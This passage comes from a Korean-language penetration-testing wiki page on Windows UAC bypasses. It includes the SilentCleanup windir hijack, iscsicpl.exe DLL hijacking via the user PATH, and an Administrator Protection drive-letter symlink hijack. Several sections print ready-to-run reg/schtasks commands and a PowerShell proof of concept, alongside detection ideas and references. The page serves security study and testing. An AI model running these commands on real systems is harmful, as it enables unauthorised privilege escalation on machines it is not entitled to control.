`SilentCleanup`은 `cleanmgr.exe`를 최고 권한으로 실행하고 사용자 환경 변수에서 `%windir%`를 확장합니다. `HKCU\Environment\windir`를 제어할 수 있으면 해당 확장을 임의의 명령으로 리디렉션해 동의 대화상자 없이 높은 무결성을 얻을 수 있습니다.<sup>[[8]](#references)</sup> 최근 빌드에서도 이 방법을 테스트해볼 가치가 있습니다. UACME는 이 기법을 여전히 유효한 것으로 다루며, 최근 이슈 추적에 따르면 Windows 11 24H2에서는 따옴표를 약간 조정하기만 하면 될 수 있습니다.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

해당 빌드에서 작업이 경로를 따옴표로 묶는 경우, 페이로드 끝에 따옴표를 붙여 다시 시도하세요(예: `cmd.exe"`). 테스트가 끝나면 `HKCU\Environment\windir`를 반드시 정리하세요.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>추가 UAC 우회

UI 흐름, COM 개체 또는 데스크톱 상호작용을 악용하는 여러 고전적인 UAC 우회 기법은 피해자의 **완전한 대화형 세션**이 필요합니다. 일반적인 `nc.exe` 셸이나 **세션 0**에서 실행되는 서비스만으로는 대개 충분하지 않습니다.

이 문제는 흔히 **meterpreter** 세션으로 해결할 수 있습니다. **Session** 값이 **1**인 **프로세스**로 마이그레이션하세요:

![ms-settings를 사용자 지정 확장명(.thm)에 연결하고 해당 확장명을 페이로드에 매핑 - 추가 UAC 우회: meterpreter 세션을 사용하면 가능합니다. Session이 ...인 프로세스로 마이그레이션하세요.](<../../images/image (863).png>)

(_explorer.exe_ 가 작동할 것입니다)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>GUI를 사용한 UAC 우회

**GUI에 접근할 수 있다면 UAC 프롬프트가 나타날 때 수락하기만 하면 됩니다.** 기술적인 우회 방법은 실제로 필요하지 않습니다. 따라서 GUI 세션을 확보하는 것만으로도 UAC가 더하는 실질적인 불편을 우회하기에 충분한 경우가 많습니다.

또한 누군가가 사용하던 GUI 세션(예를 들어 RDP를 통해)을 확보하면 **관리자 권한으로 실행 중인 도구**가 있을 수 있으며, 이 도구에서 **cmd**를 예로 들어 **관리자 권한으로** 바로 **실행**할 수 있습니다. UAC가 다시 묻지 않도록 할 수 있습니다. 예를 들면 [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif) 같은 방식입니다. 조금 더 **은밀할** 수 있습니다.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>소란스러운 무차별 대입 방식의 UAC 우회

소란스러워도 괜찮다면 [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) 같은 도구로 사용자가 수락할 때까지 권한 상승을 반복해서 요청할 수 있습니다.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>직접 우회하기 - 기본 UAC 우회 방법론

**UACME**를 살펴보면 **많은 UAC 우회 기법이 DLL 하이재킹을 악용한다는 것**을 알 수 있습니다(대개 권한이 상승된 바이너리가 쓰기 가능한 경로에 있는 공격자 제어 DLL을 로드하게 합니다). [DLL 하이재킹 취약점을 찾는 방법을 알아보려면 이 문서를 읽어보세요](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. **자동으로 권한이 상승되는** 바이너리를 찾으세요(실행 시 높은 무결성 수준으로 실행되는지 확인하세요).
2. procmon을 사용해 **DLL 하이재킹**에 취약할 수 있는 "**NAME NOT FOUND**" 이벤트를 찾으세요.
3. DLL을 C:\Windows\System32 같은 **보호된 경로**에 **작성**해야 할 수도 있습니다. 해당 위치에는 쓰기 권한이 없습니다. 다음 방법으로 이를 우회할 수 있습니다:
   1. **wusa.exe**: Windows 7, 8 및 8.1에서 사용할 수 있습니다. 이 도구는 높은 무결성 수준으로 실행되므로 보호된 경로에 CAB 파일의 내용을 압축 해제할 수 있습니다.
   2. **IFileOperation**: Windows 10.
4. 보호된 경로에 DLL을 복사한 다음 취약하고 자동으로 권한이 상승되는 바이너리를 실행하는 **스크립트**를 준비하세요.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>또 다른 UAC 우회 기법

**자동으로 권한이 상승되는 바이너리**가 **레지스트리**에서 실행할 **바이너리**나 **명령**의 **이름/경로**를 **읽으려** 하는지 살펴보는 방식입니다(바이너리가 이 정보를 **실행**할 항목으로 읽어 들이는 경우, 특히 바이너리가 이 정보를 **HKCU**에서 찾는다면 더욱 주목할 만합니다).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>`SysWOW64\iscsicpl.exe`와 사용자 `PATH`를 이용한 DLL 하이재킹으로 UAC 우회

32비트 `C:\Windows\SysWOW64\iscsicpl.exe`는 검색 순서를 이용해 `iscsiexe.dll`을 로드하도록 악용할 수 있는 **자동 권한 상승** 바이너리입니다. 악성 `iscsiexe.dll`을 **사용자 쓰기 가능** 폴더에 넣은 다음, 해당 폴더가 검색되도록 현재 사용자의 `PATH`(예: `HKCU\Environment\Path`)를 수정할 수 있다면, Windows는 **UAC 프롬프트를 표시하지 않고** 공격자의 DLL을 권한이 상승된 `iscsicpl.exe` 프로세스에 로드할 수 있습니다.<sup>[[1]](#references)[[6]](#references)</sup>

실무 참고 사항:
- 현재 사용자가 **Administrators** 그룹에 속해 있지만 UAC로 인해 **중간 무결성** 수준에서 실행 중일 때 유용합니다.
- 이 우회에는 **SysWOW64** 사본이 해당됩니다. **System32** 사본은 별도의 바이너리로 취급하고 동작을 독립적으로 검증하세요.
- 이 기법은 **자동 승격**과 **DLL 검색 순서 하이재킹**을 결합한 것이므로, 다른 UAC 우회에서 사용한 것과 동일한 ProcMon 워크플로를 활용해 누락된 DLL 로드를 검증할 수 있습니다.

최소 흐름:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

탐지 아이디어:
- `reg add` 또는 `HKCU\Environment\Path`에 대한 레지스트리 쓰기 직후 `C:\Windows\SysWOW64\iscsicpl.exe`가 실행되는 경우 경고를 발생시키세요.
- `%TEMP%` 또는 `%LOCALAPPDATA%\Microsoft\WindowsApps`와 같은 **사용자가 제어하는** 위치에서 `iscsiexe.dll`을 찾아보세요.
- `iscsicpl.exe` 실행을 예상치 못한 자식 프로세스나 표준 Windows 디렉터리 외부에서의 DLL 로드와 연관 지어 분석하세요.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>별도로 확인해 볼 만한 최신 연구

2024년 이후의 일부 공격 체인은 더 이상 고전적인 `HKCU\Software\Classes` 레지스트리 하이재킹과 유사하지 않습니다. 예를 들어 활성화 컨텍스트 캐시 포이즈닝은 **드라이브 매핑 변경**과 **DLL 리디렉션**을 연계해, `ctfmon.exe`와 같은 신뢰된 UI 또는 자동 승격 바이너리, 그리고 이후 대상인 `fodhelper.exe`를 통해 중간 무결성에서 높은 무결성으로 이동할 수 있습니다. 여기에 대규모 PoC를 중복해서 싣는 대신 다음의 간결한 페이로드 예제를 확인하세요:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>관리자 보호(미리 보기): 로그온 세션별 DOS 장치 맵을 이용한 드라이브 문자 하이재킹

> [!NOTE]
> 2026년 8월 현재, Microsoft는 여전히 관리자 보호를 **Insider 미리 보기**로 문서화하고 있습니다. 2025년 10월 배포는 되돌려졌으며 추후 다시 진행될 예정입니다. 이 공격 체인을 테스트하기 전에 **관리자 보호 기능이 포함된 관리자 승인 모드**가 실제로 활성화되어 있고 장치를 재부팅했는지 확인하세요. 기본 25H2 버전 문자열만으로는 해당 기능이 활성 상태임을 입증할 수 없습니다.<sup>[[10]](#references)</sup>

Windows 11 25H2 미리 보기 빌드의 전체 `RAiLaunchAdminProcess` / UIAccess 공격 표면은 전용 페이지를 확인하세요:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

Windows 11 25H2의 “관리자 보호”는 세션별 `\Sessions\0\DosDevices/<LUID>` 맵과 함께 섀도 관리자 토큰을 사용합니다. 첫 번째 `\??` 확인 시 `SeGetTokenDeviceMap`이 디렉터리를 지연 생성합니다. 공격자가 섀도 관리자 토큰을 **SecurityIdentification** 수준에서만 가장하면, 디렉터리는 공격자를 **소유자**로 하여 생성됩니다(`CREATOR OWNER` 상속). 따라서 `\GLOBAL??`보다 우선하는 드라이브 문자 링크를 만들 수 있습니다.<sup>[[7]](#references)</sup>

**단계:**

1. 낮은 권한의 세션에서 `RAiProcessRunOnce`를 호출해 프롬프트 없이 섀도 관리자 `runonce.exe`를 실행합니다.
2. 해당 프로세스의 기본 토큰을 **식별** 토큰으로 복제한 뒤, 공격자 소유로 `\Sessions\0\DosDevices/<LUID>`가 생성되도록 `\??`를 여는 동안 해당 토큰을 가장합니다.
3. 그 위치에 공격자가 제어하는 저장소를 가리키는 `C:` 심볼릭 링크를 만듭니다. 그러면 해당 세션의 후속 파일 시스템 접근에서 `C:`가 공격자 경로로 확인되어, 프롬프트 없이 DLL/파일 하이재킹이 가능해집니다.

**PowerShell PoC(NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

미리 보기 호스트에서 관리자 보호는 `Microsoft-Windows-LUA` 공급자 아래에 승인 및 실패를 ETW 이벤트 **15031** 및 **15032**로 기록합니다. 이벤트에는 요청자 SID, 애플리케이션 경로, 결과, 관리되는 관리자 계정, 인증 방식이 포함되므로 반복적인 익스플로잇 시도나 실패한 UI 조작도 원격 분석에서 감지됩니다.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>쓰기 가능한 공유 메모리 링을 통해 전달되는 보안 데스크톱 입력

중간 무결성 수준의 사용자가 입력 IPC에 쓸 수 있다면 보안 데스크톱 도우미가 UAC 프롬프트의 보안을 약화할 수 있습니다. 보고된 Steam 설계에서는 `IClientSecureDesktop::BStartStreaming`이 `winsta0\winlogon`에서 SYSTEM으로 `secure_desktop_capture.exe`를 시작합니다. 이 프로세스는 사용자에게 `GENERIC_ALL` 액세스 권한을 부여한 `Global\SecureDesktopInput_mem-IPCWrapper`를 노출합니다. 도우미는 링 항목을 소비하고 보안 데스크톱에서 `SendInput`을 호출합니다. 이는 UIAccess를 사용하거나 `PromptOnSecureDesktop`을 변경하는 것과는 다릅니다. 입력은 이미 해당 데스크톱에서 실행 중인 프로세스에 의해 전달됩니다. 클라이언트가 이 핸들러에 도달하는 방식은 [서비스 IPC 부트스트랩](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc)을 참조하세요. <sup>[[15]](#references)[[16]](#references)</sup>

링에는 173바이트 슬롯이 128개 있습니다. 쓰기 및 읽기 카운터는 `0x414`와 `0x418`에 있고, 슬롯 `N`은 `0x41c + 173*N`에 있습니다. 슬롯의 첫 바이트를 평문을 뜻하는 `0`으로 설정하고, 바로 뒤에 40바이트 Windows `INPUT`을 복사한 다음 쓰기 카운터를 증가시킵니다. 동의 프롬프트가 표시된 중간 무결성 수준의 관리자라면, 권한 상승을 요청하는 실행 파일을 시작한 뒤 키보드의 `Y` 키를 누르고 놓아 UAC의 긍정 응답 컨트롤을 활성화할 수 있습니다. 표준 사용자에게 표시되는 자격 증명 프롬프트에는 응답할 수 없습니다. **동의 절차는 여전히 중요합니다**. 도우미는 사용자가 현재 90일 승인 기간에 대해 `InputEnabled` 프롬프트를 승인한 뒤에만 입력을 전달합니다. 매핑에 읽기/쓰기 권한이 있다는 사실만으로 입력이 프롬프트에 도달한다고 입증되지는 않습니다. 통제된 테스트 전후의 읽기 카운터를 비교하세요. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft 문서 – 사용자 계정 컨트롤의 작동 방식](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – UAC 우회 기법 모음](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – UAC 우회 호환성 검사기 및 실행기](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI, AI를 활용해 PowerShell 백도어 생성](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Operation TrueChaos: 동남아시아 정부 기관을 겨냥한 제로데이 악용](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Windows 관리자 보호 우회](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – SilentCleanup 작업을 이용한 UAC 우회](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – UnifiedConsent, TabTip 및 Narrator의 항상 알림 우회 기법](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – 관리자 보호](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – .NET에서 로컬 Windows RPC 서버 호출](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte, 서명된 Windows 커널 루트킷으로 CoolClient 기능 강화](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: 감시하고, 정보를 훔치고, 공포를 조성하기 위해 제작된 완전 미탐지 Windows 트로이 목마](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – 밸브 조작](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – 밸브 조작 PoC](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [QuickAssist UAC 우회 원본 PoC](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Microsoft Edge WebView2 BrowserExecutableFolder 정책](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – UI Access 악용을 통한 관리자 보호 우회](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
